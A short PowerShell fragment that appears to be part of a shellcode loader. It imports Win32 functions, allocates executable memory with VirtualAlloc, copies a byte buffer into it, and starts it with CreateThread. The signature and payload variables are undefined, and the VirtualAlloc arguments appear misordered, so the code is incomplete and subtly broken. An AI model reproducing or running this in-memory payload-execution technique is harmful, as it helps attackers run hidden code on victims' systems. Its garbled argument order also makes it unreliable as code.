$n = Add-Type -MemberDefinition $sig -Name K -Namespace N -PassThru
$m = $n::VirtualAlloc(0, 0x1000, $size, 64)
for ($i=0; $i -lt $buf.Length; $i++) { [System.Runtime.InteropServices.Marshal]::WriteByte($m, $i, $buf[$i]) }
$n::CreateThread(0,0,$m,0,0,0)
